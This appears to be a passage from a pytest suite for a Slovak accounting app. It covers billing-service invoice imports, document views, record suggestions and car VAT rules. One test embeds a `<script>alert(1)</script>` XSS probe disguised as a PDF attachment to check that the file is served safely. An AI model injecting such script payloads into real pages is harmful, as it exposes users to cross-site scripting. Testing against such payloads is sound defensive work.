            return J(200, {"success": True, "code": None, "data": self.dk, "searchAfter": None} if d["dateFrom"] < "2026-06" else {"success": False, "code": "APP_NO_MORE_DATA", "data": None})
        if path == "/v2/documents/invoice-attachments/get":
            return J(200, [{"documentId": d["documentId"], "downloadUrl": "https://subor/xml", "fileName": "faktura.xml", "fileType": "primary"}] if d["documentId"] == "dx" else [])
        return J(200, [{"documentId": d["documentIds"][0], "downloadUrl": "https://subor/pdf", "fileName": "scan.pdf", "fileType": "primary"}])


def _kros_inv(no="KF1", typ=0, items=((100.0, 23), (50.0, 5)), **k):
    pr = lambda n, r: {"documentPrices": {"unitPrice": n, "totalPrice": n, "totalPriceInclVat": round(n * (1 + r / 100), 2)}}
    net, vat = sum(n for n, _ in items), round(sum(n * r / 100 for n, r in items), 2)
    return {"id": 9, "documentNumber": no, "invoiceType": typ, "issueDate": "2026-12-06T00:00:00", "dueDate": "2026-12-20T00:00:00", "deliveryDate": "2026-12-06T00:00:00", "variableSymbol": "20261", "lastModifiedTimestamp": "2026-12-06T08:00:00",
            "myCompany": {"registrationId": "51000001", "taxId": "2021000001", "address": {"businessName": "Klient KROS"}}, "partner": {"registrationId": "99000777", "taxId": "2099000777", "vatId": "SK2099000777",
            "address": {"businessName": "Odberateľ KROS, a. s.", "street": "Krátka 2", "city": "Žilina", "postCode": "01001", "country": "Slovensko"}}, "items": [{"name": f"Položka {r} %", "amount": 1, "vatRate": r, "prices": pr(n, r)} for n, r in items],
            "vatBreakdowns": [{"vatRate": r, "totalPrice": n, "vatTotalPrice": round(n * r / 100, 2)} for n, r in items], "prices": {"currency": "EUR", "documentPrices": {"totalPrice": net, "vatTotalPrice": vat, "totalPriceInclVat": round(net + vat, 2)}}, **k}


def test_billing_superfaktura(monkeypatch):
    """Faktúry zo SuperFaktúry: kľúč sa overí proti IČO a nevráti sa; faktúra príde raz, s PDF, správnou daňou a bez schválenia;
    dobropis je záporný; zľava na celú faktúru a nulová sadzba sa označia; zmena u klienta doklad neprepíše, len sa ohlási."""
    from app import billing, db
    srv = _Fakt(); monkeypatch.setattr(billing, "request", srv)
    c, u, _ = _postar_firm("Klient SF s. r. o."); b = u + "/billing"
    assert [x["configured"] for x in C.get(b).json()] == [False] * 3
    assert C.post(b + "/superfaktura/pull", json={}).status_code == 400
    r = C.put(b + "/superfaktura", json={"login": "a@example.sk", "api_key": "zly-kluc-12345"})
    assert r.status_code == 400 and "odmietnuté" in r.json()["detail"]
    srv.ico, srv.dic = "11111111", "2099999999"
    r = C.put(b + "/superfaktura", json={"login": "a@example.sk", "api_key": "dobry-kluc-12345"})
    assert r.status_code == 400 and "nie je firma s IČO" in r.json()["detail"] and not C.get(b).json()[0]["configured"]      # účet inej firmy sa neuloží
    srv.ico = "51000001"
    r = C.put(b + "/superfaktura", json={"login": "a@example.sk", "api_key": "dobry-kluc-12345"})
    assert r.status_code == 200 and r.json()["remote_company"] == "77" and "dobry" not in r.text + C.get(b).text
    F = srv.sf_inv
    srv.sf = [F(1, "2026001", [("Dizajn", 2, 100, 23), ("Kniha", 1, 40, 5)]), F(2, "D2026001", [("Vrátenie", 1, 50, 23)], "cancel"),
              F(3, "2026002", [("Práca", 1, 100, 23)], summary={"vat_base_separate": {"23": 90}, "vat_separate": {"23": 20.7}}, amount="90.00", vat="20.70"),
              F(4, "2026003", [("Služba", 1, 300, 0)], client={"ic_dph": "CZ12345678", "Country": {"iso": "cz", "eu": True}, "ico": "12345678", "dic": "", "name": "Česká firma"}),
              F(5, "Z1", [("Záloha", 1, 10, 23)], "proforma")]
    r = C.post(b + "/superfaktura/pull", json={"since": "2026-01-01"}).json()
    assert len(r["imported"]) == 4 and not r["failed"] and not r["duplicate"], r
    doc = {x["ext_number"]: C.get(u + f"/documents/{x['id']}").json() for x in r["imported"]}
    a = doc["2026001"]
    assert a["kind"] == "FV" and a["status"] == "proposed" and a["total"] == 288 and a["number"].startswith("FVX") and a["file_name"].endswith(".pdf") and a["source"] == "superfaktura" and a["date_tax"] == "2026-12-04"
    side = lambda d, acc: round(sum(e["amount"] for e in d["entries"] if e["d"][:3] == acc) - sum(e["amount"] for e in d["entries"] if e["md"][:3] == acc), 2)
    assert side(a, "602") == 240 and side(a, "343") == 48 and side(a, "311") == -288
    assert a["meta"]["external"] is True and not a["meta"].get("flags")
    n = doc["D2026001"]
    assert n["total"] == -61.5 and abs(sum(e["amount"] * (1 if e["md"][:3] == "311" else -1) for e in n["entries"]) + 61.5) < 0.005
    z = doc["2026002"]
    assert z["total"] == 110.7 and "zľava na celú faktúru" in z["meta"]["flags"][0] and z["meta"]["external"] is True and abs(sum(e["amount"] for e in z["entries"]) - 110.7) < 0.005
    e = doc["2026003"]
    assert e["total"] == 300 and "iného členského štátu" in e["meta"]["flags"][0] and {x["vat_code"] for x in e["entries"]} <= {"VEUS", "VEUT", None}
    assert C.post(u + f"/documents/{a['id']}/ipostar", json={}).status_code == 400              # faktúra z iného programu sa cez poštára neposiela
    # druhé prevzatie nič nepridá; zmenu ohlási; zmazaný doklad sa nevráti
    srv.sf[0]["Invoice"]["modified"] = "2026-12-20 10:00:00"
    assert C.delete(u + f"/documents/{n['id']}").status_code == 200
    r = C.post(b + "/superfaktura/pull", json={}).json()
    assert not r["imported"] and [x["number"] for x in r["changed"]] == ["2026001"] and C.get(u + f"/documents/{a['id']}").json()["total"] == 288
    # tá istá faktúra už nahratá inak: neprevezme sa druhý raz
    srv.sf.append(F(6, "2026001", [("Dizajn", 1, 1, 23)]))
    r = C.post(b + "/superfaktura/pull", json={}).json()
    assert [x["id"] for x in r["duplicate"]] == [a["id"]] and not r["imported"]
    # náklady sa preberajú, len keď si ich kancelária zapne
    srv.exp = [{"Expense": {"id": "2", "name": "Nájom", "document_number": "NF7", "total": "123.0000", "amount": 100, "created": "2026-12-01", "due": "2026-12-15", "delivery": "2026-12-01", "currency": "EUR", "variable": "7", "modified": "x"},
                "Client": {"name": "Prenajímateľ, a. s.", "ico": "99000991", "ic_dph": "SK2020999001"}, "ExpenseBasicRate": [{"tax": "23.00", "amount": "100.0000", "total": "123.0000"}]}]
    assert not C.post(b + "/superfaktura/pull", json={}).json()["imported"]
    assert C.put(b + "/superfaktura", json={"received": True}).status_code == 200                 # prázdny kľúč ostáva pôvodný
    r = C.post(b + "/superfaktura/pull", json={}).json()
    x = C.get(u + f"/documents/{r['imported'][0]['id']}").json()
    assert x["kind"] == "FP" and x["total"] == 123 and any(v["vat_code"] == "N23" for v in x["entries"])
    db.run("DELETE FROM billing_links"); db.commit()


def test_billing_kros_doklado_and_odd_answers(monkeypatch):
    """KROS Fakturácia (len vystavené, výzva na platbu sa vynechá, cudzí token neprejde), Doklado (pôvodný súbor: XML z Peppolu alebo PDF)
    a odpovede, ktorým program nerozumie: vždy chyba, nikdy nie ticho 'nič nové', a dátum posledného prevzatia sa neposunie."""
    from app import billing, db
    srv = _Fakt(); monkeypatch.setattr(billing, "request", srv); monkeypatch.setattr(billing.time, "sleep", lambda s: None)
    c, u, _ = _postar_firm("Klient KROS s. r. o."); b = u + "/billing"
    srv.kros = [_kros_inv(myCompany={"registrationId": "99999999"})]
    assert "patrí inej firme" in C.put(b + "/kros", json={"api_key": "token-kros-123456"}).json()["detail"]
    srv.kros = [_kros_inv(), _kros_inv("KD1", 1, ((20.0, 23),), id=10, creditedInvoiceNumber="KF1"), _kros_inv("VP1", 2, id=11)]
    assert C.put(b + "/kros", json={"api_key": "token-kros-123456"}).json()["account"] == "Klient KROS"
    r = C.post(b + "/kros/pull", json={"since": "2026-01-01"}).json()
    d = {x["ext_number"]: C.get(u + f"/documents/{x['id']}").json() for x in r["imported"]}
    assert set(d) == {"KF1", "KD1"} and d["KF1"]["total"] == 175.5 and d["KD1"]["total"] == -24.6 and d["KD1"]["meta"]["corrects"]["number"] == "KF1", r
    assert {e["vat_code"] for e in d["KF1"]["entries"] if e["vat_code"]} == {"V23", "V5"}
    last = C.get(b).json()[1]["last_pull"]
    assert last
    # nezrozumiteľné odpovede
    for bad in ((200, {}, b"<html>"), (200, {}, b'{"items": 1}'), (500, {}, b"")):
        srv.bad = bad
        r = C.post(b + "/kros/pull", json={})
        assert r.status_code == 502, r.text
    srv.bad = None
    broken = _kros_inv("KF2", id=12); broken["items"][0]["prices"] = {}
    srv.kros = [broken, _kros_inv("KF3", id=13)]
    r = C.post(b + "/kros/pull", json={}).json()
    assert [x["number"] for x in r["failed"]] == ["KF2"] and [x["ext_number"] for x in r["imported"]] == ["KF3"] and C.get(b).json()[1]["last_pull"] == last      # pokazená faktúra ostatné nezastaví
    # Doklado: pôvodný súbor
    files = {"https://subor/xml": (ROOT / "sample" / "peppol_faktura_prijata.xml").read_bytes(), "https://subor/pdf": b"%PDF-1.4 sken"}
    monkeypatch.setattr(billing, "fetch_file", files.__getitem__)
    srv.dk = [{"documentId": "dx", "subType": "received_invoice", "invoiceNumber": "X1"}, {"documentId": "dp", "subType": "issued_invoice", "invoiceNumber": "P1"}]
    assert C.put(b + "/doklado", json={"api_key": "doklado-kluc-1234", "received": True}).json()["account"] == "IČO 51000001"
    r = C.post(b + "/doklado/pull", json={"since": "2026-01-01"}).json()
    k = {x["ext_number"]: C.get(u + f"/documents/{x['id']}").json() for x in r["imported"]}
    assert k["X1"]["kind"] == "FP" and k["X1"]["entries"] and k["P1"]["kind"] == "FV" and k["P1"]["file_name"] == "scan.pdf" and k["P1"]["status"] == "inbox", r
    assert not C.post(b + "/doklado/pull", json={}).json()["imported"]
    # kľúče nejdú do exportu firmy ani k tým, ktorí smú len čítať
    admin, s = _with_users({"readonly": c, "owner": c})
    try:
        assert s["readonly"].get(b).status_code in (403, 404) and s["owner"].get(b).status_code in (403, 404)
        assert "token-kros" not in admin.get(b).text
    finally:
        _no_users()
    db.run("DELETE FROM billing_links"); db.commit()


def test_document_workspace_rows_view_and_proposal_again(tmp_path):
    """Doklad cez celé okno: riadky návrhu sa mažú, vracajú a pridávajú pri doklade, návrh znova povie, čo zmenil a nezahodí upozornenia,
    XML, výpis a Word majú čitateľnú podobu, vložené PDF sa dá otvoriť, dlhé zdôvodnenie modelu sa ukladá celé."""
    import base64
    from app import ai, docview, engine, peppol, reader
    c = C.post("/api/v1/companies", json={"name": "Plocha dokladu s. r. o.", "ico": "99000771", "ic_dph": "SK2099000771", "vat_payer": 1, "year": 2026}).json()
    V = f"/api/v1/c/{c['id']}"
    src = (ROOT / "sample" / "peppol_faktura_prijata.xml").read_bytes()
    pdf = b"%PDF-1.4\n%%EOF"
    att = ('<cac:AdditionalDocumentReference xmlns:cac="' + peppol.NS["cac"] + '" xmlns:cbc="' + peppol.NS["cbc"] + '"><cbc:ID>1</cbc:ID><cac:Attachment>'
           '<cbc:EmbeddedDocumentBinaryObject mimeCode="application/pdf" filename="faktura.pdf">' + base64.b64encode(pdf).decode() + '</cbc:EmbeddedDocumentBinaryObject></cac:Attachment></cac:AdditionalDocumentReference>'
           '<cac:AdditionalDocumentReference xmlns:cac="' + peppol.NS["cac"] + '" xmlns:cbc="' + peppol.NS["cbc"] + '"><cbc:ID>2</cbc:ID><cac:Attachment>'
           '<cbc:EmbeddedDocumentBinaryObject mimeCode="application/pdf" filename="skript.pdf">' + base64.b64encode(b"<script>alert(1)</script>").decode() + '</cbc:EmbeddedDocumentBinaryObject></cac:Attachment></cac:AdditionalDocumentReference>').encode()
    cut = src.index(b"<cac:AccountingSupplierParty")
    xml = src[:cut] + att + src[cut:]
    d = C.post(V + "/inbox?filename=fa.xml", content=xml).json()
    did, D = d["id"], V + f"/documents/{d['id']}"
    assert d["kind"] == "FP" and len(d["entries"]) == 4
    # ---- čitateľná podoba
    v = C.get(D + "/view").json()
    assert v["kind"] == "invoice" and v["number"] == "2026120045" and v["total"] == 1574.4 and [x["name"] for x in v["files"]] == ["faktura.pdf", "skript.pdf"]
    r = C.get(D + "/attachment/0")
    assert r.content == pdf and r.headers["content-type"] == "application/pdf" and "sandbox" in r.headers["content-security-policy"]
    r = C.get(D + "/attachment/1")          # čo sa tvári ako PDF a nie je ním, sa v okne neotvorí
    assert r.headers["content-type"] == "application/octet-stream" and r.headers["content-disposition"].startswith("attachment")
    assert C.get(D + "/attachment/2").status_code == 404
    s = C.get(D + "/view?source=1").json()["text"]
    assert "<cbc:ID>2026120045</cbc:ID>" in s and "ns0:" not in s
    st = docview.view((ROOT / "sample" / "vypis_camt053_2026-11.xml").read_bytes(), "v.xml")
    assert st["kind"] == "statement" and len(st["rows"]) == 7 and st["income"] == 12300 and st["expense"] == 3682.59
    w = docview.view((ROOT / "sample" / "ai" / "faktura_preklady.docx").read_bytes(), "f.docx")
    assert w["kind"] == "sheet" and any("rows" in b for b in w["blocks"])
    assert docview.view(b"<a><b>1</b></a>", "x.xml")["kind"] == "text" and docview.view(b"<a><b>", "x.xml")["kind"] == "text" and docview.view(None, "x")["kind"] == "none"
    assert docview.view(b"%PDF-1.7", "bez pripony")["kind"] == "pdf"
    # ---- mazanie, vrátenie a pridanie riadkov
    last = d["entries"][-1]
    assert C.delete(V + f"/entries/{last['id']}").status_code == 200
    rows = C.get(D).json()["entries"]
    assert len(rows) == 3
    x = C.put(D + "/entries", json={"entries": []}).json()
    assert x["status"] == "inbox" and x["entries"] == []
    x = C.put(D + "/entries", json={"entries": rows}).json()
    key = lambda e: (e["date"], e["text"], e["md"], e["d"], e["amount"], e["vat_code"], e["vat_part"], e["partner_id"], e["ref"], e["pp"])
    assert x["status"] == "proposed" and [key(e) for e in x["entries"]] == [key(e) for e in rows] and all(e["status"] == "draft" for e in x["entries"])
    assert C.put(D + "/entries", json={"entries": [{**rows[0], "partner_id": 1}]}).status_code == 404          # partner inej firmy
    assert len(C.get(D).json()["entries"]) == 3
    assert C.put(D + "/entries", json={}).status_code == 400
    C.put(D + "/entries", json={"entries": []})
    e = C.post(V + "/entries", json={"doc_id": did, "date": "2026-12-01", "text": "Nájom", "md": "518", "d": "321", "amount": 1200, "vat_code": "N23", "partner_id": d["partner_id"], "ref": d["vs"], "with_vat": True})
    x = C.get(D).json()
    assert e.status_code == 200 and x["status"] == "proposed" and [(r["md"], r["d"], r["amount"], r["vat_part"]) for r in x["entries"]] == [("518", "321", 1200, "Z"), ("343", "321", 276, "D")]
    C.post(V + "/entries", json={"doc_id": did, "date": "2026-12-01", "text": "bez kódu", "md": "518", "d": "321", "amount": 5, "with_vat": True})
    assert len(C.get(D).json()["entries"]) == 3
    # posledný riadok návrhu: doklad ide späť medzi doklady na spracovanie
    for r in C.get(D).json()["entries"]:
        C.delete(V + f"/entries/{r['id']}")
    assert C.get(D).json()["status"] == "inbox"
    # ---- návrh znova: rovnaký výsledok sa povie, upozornenia z faktúry ostávajú
    a1 = C.post(D + "/propose").json()
    assert a1["proposal"]["before"] == 0 and a1["proposal"]["after"] == 4 and not a1["proposal"]["same"]
    a2 = C.post(D + "/propose").json()
    assert a2["proposal"]["same"] and a2["proposal"]["before"] == a2["proposal"]["after"] == 4
    pre = xml.replace(b"2026120045", b"2026120099").replace(b"<cbc:PayableAmount", b'<cbc:PrepaidAmount currencyID="EUR">100.00</cbc:PrepaidAmount><cbc:PayableAmount')
    z = C.post(V + "/inbox?filename=fb.xml", content=pre).json()
    assert "preddavok" in z["ai_note"] and z["ai_conf"] <= 0.5
    z = C.post(V + f"/documents/{z['id']}/propose").json()
    assert "preddavok" in z["ai_note"] and z["ai_conf"] <= 0.5
    # ---- zdôvodnenie modelu sa ukladá celé, veľmi dlhé sa skráti viditeľne na konci slova
    long = "Prvý riadok je nájomné podľa zmluvy, preto účet 518. " * 30
    old, ask = engine.config(), engine.ask
    assert C.patch(V, json={"ai_read": 1}).status_code == 200
    try:
        C.put("/api/v1/ai", json={"engine": "replay", "replay": str(tmp_path)})
        engine.ask = lambda *a, **k: {"lines": [{"account": "518", "base": 1280, "vat_code": "N23", "rate": 23, "text": "Nájom"}], "confidence": 0.9, "note": long}
        y = C.post(D + "/propose").json()
        assert y["proposal"]["before"] == 4 and y["proposal"]["after"] == 2 and long.strip() in y["ai_note"] and len(long) > 1500
    finally:
        engine.ask = ask
        C.put("/api/v1/ai", json={"engine": "off", "replay": ""})
    assert reader.cut("jedna dva tri", 9) == "jedna …" and reader.cut("jedna", 9) == "jedna"
    assert C.post(D + "/post", json={"force": True}).status_code == 200
    assert C.put(D + "/entries", json={"entries": []}).status_code == 400 and C.post(D + "/propose").status_code == 400


def test_suggestions_for_records_from_a_document():
    """Návrhy do evidencií pri doklade: z čítania modelom aj z riadkov, založený záznam sa pripojí, odmietnutý návrh sa nevracia, nič sa nezakladá samo."""
    from app import db, reader, suggest
    c = C.post("/api/v1/companies", json={"name": "Evidencie s. r. o.", "ico": "99000772", "ic_dph": "SK2099000772", "vat_payer": 1, "year": 2026}).json()
    V = f"/api/v1/c/{c['id']}"
    got = reader.clean({"type": "invoice", "summary": "x" * 900, "records": [
        {"obj": "asset", "why": "stroj", "fields": {"name": "Laserová rezačka", "cost": "4200,50", "date_in": "2026-12-05", "tax_group": 2, "account": "022", "cudzie": "x"}},
        {"obj": "vehicle", "fields": {"plate": "ba 123-xy", "name": "Škoda", "category": "M9", "ccm": "1968", "fuel": "std", "first_registration": "nie"}},
        {"obj": "schedule", "fields": {"kind": "op_lease", "amount": 400, "n": 24, "first_due": "2027-01-15"}}, {"obj": "schedule", "fields": {"kind": "iné", "amount": 1}}, {"obj": "účet"}, "text"]})
    assert len(got["summary"]) == 900 and [r["obj"] for r in got["records"]] == ["asset", "vehicle", "schedule"]
    assert got["records"][0]["fields"] == {"name": "Laserová rezačka", "cost": 4200.5, "date_in": "2026-12-05", "tax_group": 2, "account": "022"}
    assert got["records"][1]["fields"] == {"plate": "BA123XY", "name": "Škoda", "dmv_ccm": 1968.0, "dmv_fuel": "std"}
    d = C.post(V + "/documents", json={"kind": "FP", "partner": "Dodávateľ strojov", "ext_number": "S1", "date_issue": "2026-12-05", "lines": [{"account": "042", "base": 4200.5, "vat_code": "N23", "text": "Vozidlo Škoda BA123XY"}]}).json()
    D = V + f"/documents/{d['id']}"
    s = {x["obj"]: x for x in C.get(D).json()["suggest"]}
    assert s["asset"]["source"] == "program" and s["asset"]["fields"]["cost"] == 4200.5 and s["asset"]["fields"]["account"] == "022" and s["vehicle"]["fields"]["plate"] == "BA123XY" and "schedule" not in s
    assert not C.get(V + "/assets").json()["rows"] and not C.get(V + "/vehicles").json()       # návrh sám nič nezaloží
    db.run("UPDATE documents SET meta=? WHERE id=?", (json.dumps({"read": {"type": "invoice", "records": got["records"]}}), d["id"])); db.commit()
    s = {x["obj"]: x for x in C.get(D).json()["suggest"]}
    assert s["asset"]["source"] == "ai" and s["asset"]["fields"]["acc_months"] == 72 and s["schedule"]["fields"]["n"] == 24
    a = C.post(V + "/assets", json={**{k: s["asset"]["fields"][k] for k in ("name", "cost", "date_in", "account", "tax_group", "acc_months")}}).json()["asset"]["id"]
    C.post(V + "/links", json={"obj": "asset", "obj_id": a, "doc_id": d["id"]})
    v = C.post(V + "/vehicles", json={"plate": "BA123XY", "name": "Škoda", "asset_id": a}).json()["id"]
    assert C.post(V + "/links", json={"obj": "vehicle", "obj_id": v, "doc_id": d["id"]}).status_code == 200
    x = C.get(D).json()
    assert [q["obj"] for q in x["suggest"]] == ["schedule"] and {q["obj"]: q["label"] for q in x["links"]}["vehicle"] == "BA123XY Škoda"
    assert C.post(D + "/suggest", json={"obj": "schedule"}).json()["suggest"] == [] and C.post(D + "/suggest", json={"obj": "iné"}).status_code == 400
    assert [q["obj"] for q in C.post(D + "/suggest", json={"obj": "schedule", "off": False}).json()["suggest"]] == ["schedule"]
    assert C.delete(V + f"/vehicles/{v}").status_code == 200 and "vehicle" not in {q["obj"] for q in C.get(D).json()["links"]}


def test_own_invoice_of_the_next_year_starts_its_series_at_one():
    """Faktúra vystavená mimo programu, nahratá v decembri a vystavená v januári: poradové číslo nového roka je 0001."""
    import importlib.util
    spec = importlib.util.spec_from_file_location("ai_samples_fvx", ROOT / "tools" / "ai_samples.py"); smp = importlib.util.module_from_spec(spec); spec.loader.exec_module(smp)
    me = {"name": "Rad FVX s. r. o.", "addr": "Skúšobná 1, 811 01 Bratislava", "ico": "99000773", "dic": "2099000773", "ic_dph": "SK2099000773"}
    cus = {"name": "Ateliér Kocka, s. r. o.", "addr": "Kupecká 3, 917 01 Trnava", "ico": "99000301", "dic": "2099000301", "ic_dph": "SK2099000301"}
    c = C.post("/api/v1/companies", json={"name": me["name"], "ico": me["ico"], "dic": me["dic"], "ic_dph": me["ic_dph"], "vat_payer": 1, "year": 2026}).json()
    V = f"/api/v1/c/{c['id']}"
    for n, want in (("2031001", "FVX2031-0001"), ("2031002", "FVX2031-0002")):
        d = C.post(V + f"/inbox?filename={n}.pdf", content=smp.invoice("Faktúra", n, me, cus, "2031-01-04", "2031-01-18", [("Projekt", 1000.0, 23)], n)).json()
        r = C.post(V + f"/documents/{d['id']}/read?wait=1&model=0")
        assert r.status_code == 200, r.text
        assert C.get(V + f"/documents/{d['id']}").json()["number"] == want


def test_heic_and_tiff_photos_are_shown_and_read_as_jpeg():
    """Fotka HEIC z iPhonu a TIFF: obrazovka ich dostane ako JPEG a tým istým prevodom idú modelu (do 27. 12. 2026 každé HEIC skončilo „Obrázok sa nedá otvoriť“)."""
    import io
    import pytest
    from PIL import Image
    from app import reader
    pytest.importorskip("pillow_heif").register_heif_opener()
    c = C.post("/api/v1/companies", json={"name": "Fotky s. r. o.", "ico": "99000774", "year": 2026}).json()
    V = f"/api/v1/c/{c['id']}"
    for fmt, name, kind in (("HEIF", "blok.heic", "heic"), ("TIFF", "blok.tiff", "image"), ("MPO", "blok.jpg", "image")):
        b = io.BytesIO(); Image.new("RGB", (640, 480), "white").save(b, fmt)
        assert reader.sniff(b.getvalue(), name) == kind and reader.image_jpeg(b.getvalue(), kind == "heic")[:3] == b"\xff\xd8\xff"
        d = C.post(V + f"/inbox?filename={name}", content=b.getvalue()).json()
        r = C.get(V + f"/documents/{d['id']}/file?jpeg=1")
        assert r.status_code == 200 and r.headers["content-type"] == "image/jpeg" and Image.open(io.BytesIO(r.content)).size == (640, 480)
    d = C.post(V + "/inbox?filename=zly.tiff", content=b"II*\x00" + b"x" * 50).json()
    assert C.get(V + f"/documents/{d['id']}/file?jpeg=1").status_code == 400


# ------------------------------------------------------------------ 27. 12. 2026 večer: osobné auto a DPH (§ 85n), evidencie z odpovede modelu, zmluvy, dobropis
def _samples():
    import importlib.util
    spec = importlib.util.spec_from_file_location("ai_samples_reg", ROOT / "tools" / "ai_samples.py"); smp = importlib.util.module_from_spec(spec); spec.loader.exec_module(smp)
    return smp


_Z = {"n": 0}


def _firm(name, **kw):
    _Z["n"] += 1
    ico = f"990008{_Z['n']:02d}"
    c = C.post("/api/v1/companies", json={"name": name, "ico": ico, "dic": f"20{ico}", "ic_dph": f"SK20{ico}", "vat_payer": 1, "year": 2026, **kw}).json()
    from app import db
    return db.one("SELECT * FROM companies WHERE id=?", (c["id"],)), f"/api/v1/c/{c['id']}"


def _inbox_doc(V, lines, records=None, partner="Autosalón Vzor, s. r. o.", date="2026-12-18", sign=1, **meta):
    """Prijatý doklad s prečítanými riadkami [(text, základ, sadzba)] a záznamami z čítania, zatiaľ bez návrhu."""
    from app import db, ledger
    cid = int(V.rsplit("/", 1)[1])
    ls = [{"name": t, "base": sign * b, "rate": r, "vat": round(sign * b * r / 100, 2)} for t, b, r in lines]
    pid = ledger.get_or_create_partner(cid, {"name": partner})
    _Z["n"] += 0
    _Z["doc"] = _Z.get("doc", 0) + 1
    did = ledger.create_document(cid, {"kind": "FP", "status": "inbox", "source": "upload", "partner_id": pid, "ext_number": f"AUT{_Z['doc']}", "vs": f"77{_Z['doc']:04d}", "date_issue": date, "date_tax": date,
                                       "total": round(sum(x["base"] + x["vat"] for x in ls), 2), "text": lines[0][0],
                                       "meta": {"lines": ls, "total_net": round(sum(x["base"] for x in ls), 2), "read": {"type": "invoice", "records": records or [], "summary": ""}, **meta}})
    db.commit()
    return did


_CAR = [{"obj": "vehicle", "fields": {"name": "Škoda Octavia Combi", "dmv_cat": "M1"}}]


def _in_english(texts):
    """Každý text má anglický preklad: priamo, alebo podľa šablóny s miestami (tak ho hľadá aj obrazovka)."""
    import importlib.util, re as _re
    spec = importlib.util.spec_from_file_location("i18n_tool2", ROOT / "tools" / "i18n.py"); tool = importlib.util.module_from_spec(spec); spec.loader.exec_module(tool)
    srv = tool.dictionary("i18n_en_srv.js")
    rx = [_re.compile("^" + "(.*?)".join(_re.escape(x) for x in _re.split(r"\{\d+\}", k)) + "$", _re.S) for k in srv if _re.search(r"\{\d+\}", k) and sum(ch.isalpha() for ch in _re.sub(r"\{\d+\}", "", k)) >= 12]
    return [t for t in texts if t and t not in srv and not any(r.match(t) for r in rx)]


def _said(x):
    """Upozornenia návrhu (za POZOR) a upozornenia pri otvorenom doklade."""
    note = x["ai_note"] or ""
    return [*(note.split(" | POZOR: ", 1)[1].split("; ") if " | POZOR: " in note else []), *(p for p in note.split(" | POZOR: ")[0].split("; ") if p.startswith(("vozidlo ", "dobropis "))), x["car"]["warn"], *x["car"]["hints"]]


def _rows_of(d):
    return [(e["md"], e["d"], e["amount"], e["vat_code"], e["vat_part"]) for e in d["entries"]]


def _with_model(answer, fn):
    """Spustí fn s modelom, ktorý na predkontáciu odpovie answer (dict alebo funkcia z textu otázky)."""
    from app import engine
    import tempfile as _t
    ask = engine.ask
    seen = []
    def fake(purpose, system, parts, **k):
        seen.append(system)
        return json.loads(json.dumps(answer))
    try:
        C.put("/api/v1/ai", json={"engine": "replay", "replay": _t.gettempdir()})
        engine.ask = fake
        return fn(), seen
    finally:
        engine.ask = ask
        C.put("/api/v1/ai", json={"engine": "off", "replay": ""})


def test_passenger_car_half_deduction_from_document_to_vat_return_and_asset_card(tmp_path):
    """Faktúra za auto M1, základ 28 000, DPH 6 440, dodanie 18. 12. 2026. Ručne podľa § 85n ods. 1: odpočet 50 % = 3 220, neodpočítaných 3 220 zvyšuje
    cenu na 31 220. To isté po čítaní bez modelu, s modelom, ktorý vráti celú sumu s N0, aj s modelom, ktorý odpovie správne."""
    smp = _samples()
    c, V = _firm("Auto polovica s. r. o.", iban="SK8002000000001000000801")
    me = {"name": c["name"], "addr": "Skúšobná 5, 811 01 Bratislava", "ico": c["ico"], "dic": c["dic"], "ic_dph": c["ic_dph"]}
    files = smp.registers(tmp_path, me)
    want = [("042", "321", 28000, "N23", "Z"), ("042", "321", 3220, "N23", "N"), ("343", "321", 3220, "N23", "D")]
    # ---- bez modelu: text PDF, slová a VIN stačia na účet 042 aj na rozdelenie dane (predtým 518 a plný odpočet)
    d = C.post(V + "/inbox?filename=faktura_auto.pdf", content=files["faktura_auto.pdf"]).json()
    assert C.post(V + f"/documents/{d['id']}/read?wait=1&model=0").status_code == 200
    x = C.get(V + f"/documents/{d['id']}").json()
    assert _rows_of(x) == want and "50 %" in x["ai_note"] and "kategória vozidla" not in x["ai_note"], x["ai_note"]
    q = next(q for q in x["suggest"] if q["obj"] == "vehicle"); assert q["source"] == "program" and (q["fields"]["plate"], q["fields"]["vin"], q["fields"]["dmv_cat"]) == ("BA883XY", "TMBSKUSKA26000001", "M1")
    C.delete(V + f"/documents/{d['id']}")
    # ---- čítanie modelom (záznam odpovede s kódmi aj s popisom) a návrh pravidiel
    C.patch(V, json={"ai_read": 1})
    try:
        C.put("/api/v1/ai", json={"engine": "replay", "replay": str(tmp_path / "zaznamy")})
        d = C.post(V + "/inbox?filename=faktura_auto.pdf", content=files["faktura_auto.pdf"]).json()
        C.post(V + f"/documents/{d['id']}/read?wait=1")
    finally:
        C.put("/api/v1/ai", json={"engine": "off", "replay": ""})
    D = V + f"/documents/{d['id']}"
    x = C.get(D).json()
    assert _rows_of(x) == want and x["total"] == 34440 and all(q in x["ai_note"] for q in ("§ 85n ods. 1", "ods. 4", "ods. 5", "ods. 9")), x["ai_note"]
    assert "kategória vozidla na doklade nie je" not in x["ai_note"] and x["car"] == {"warn": None, "hints": [], "recalc": None} and not x["suggest_lost"]
    s = {q["obj"]: q["fields"] for q in x["suggest"]}
    assert s["asset"]["cost"] == 31220 and s["asset"]["account"] == "022"
    assert s["vehicle"] == {"plate": "BA883XY", "name": "Škoda Octavia Combi 2.0 TDI", "dmv_cat": "M1", "dmv_first_reg": "2026-12-18", "dmv_ccm": 1968, "dmv_kw": 110, "dmv_fuel": "std", "vin": "TMBSKUSKA26000001"}
    # ---- model navrhne celú sumu s N0, vlastné rozdelenie, alebo účet 518: program vráti riadky podľa dokladu a povie to
    for bad in ([{"account": "042", "base": 34440, "vat_code": "N0", "rate": 0, "text": "Škoda Octavia"}],
                [{"account": "042", "base": 28000, "vat_code": "N23", "rate": 23, "vat": 3220}, {"account": "042", "base": 3220, "vat_code": "N0", "rate": 0}],
                [{"account": "042", "base": 31220, "vat_code": "N0", "rate": 0}, {"account": "343", "base": 3220, "vat_code": "N0", "rate": 0}],
                [{"account": "518", "base": 28000, "vat_code": "N23", "rate": 23}]):
        x, seen = _with_model({"lines": bad, "confidence": 0.9, "note": "Odpočet je podľa § 49 ods. 2 vylúčený."}, lambda: C.post(D + "/propose").json())
        assert _rows_of(x) == want and "program ich nahradil" in x["ai_note"], (bad, _rows_of(x), x["ai_note"])
    assert "§ 85n" in seen[0] and "nikdy celú sumu s kódom N0" in seen[0]
    x, _ = _with_model({"lines": [{"account": "022", "base": 28000, "vat_code": "N23", "rate": 23, "text": "Auto"}], "confidence": 0.9, "note": "Auto na 022."}, lambda: C.post(D + "/propose").json())
    assert _rows_of(x) == [("022", *r[1:]) if r[0] == "042" else r for r in want] and "program ich nahradil" not in x["ai_note"] and "§ 85n" in x["ai_note"]
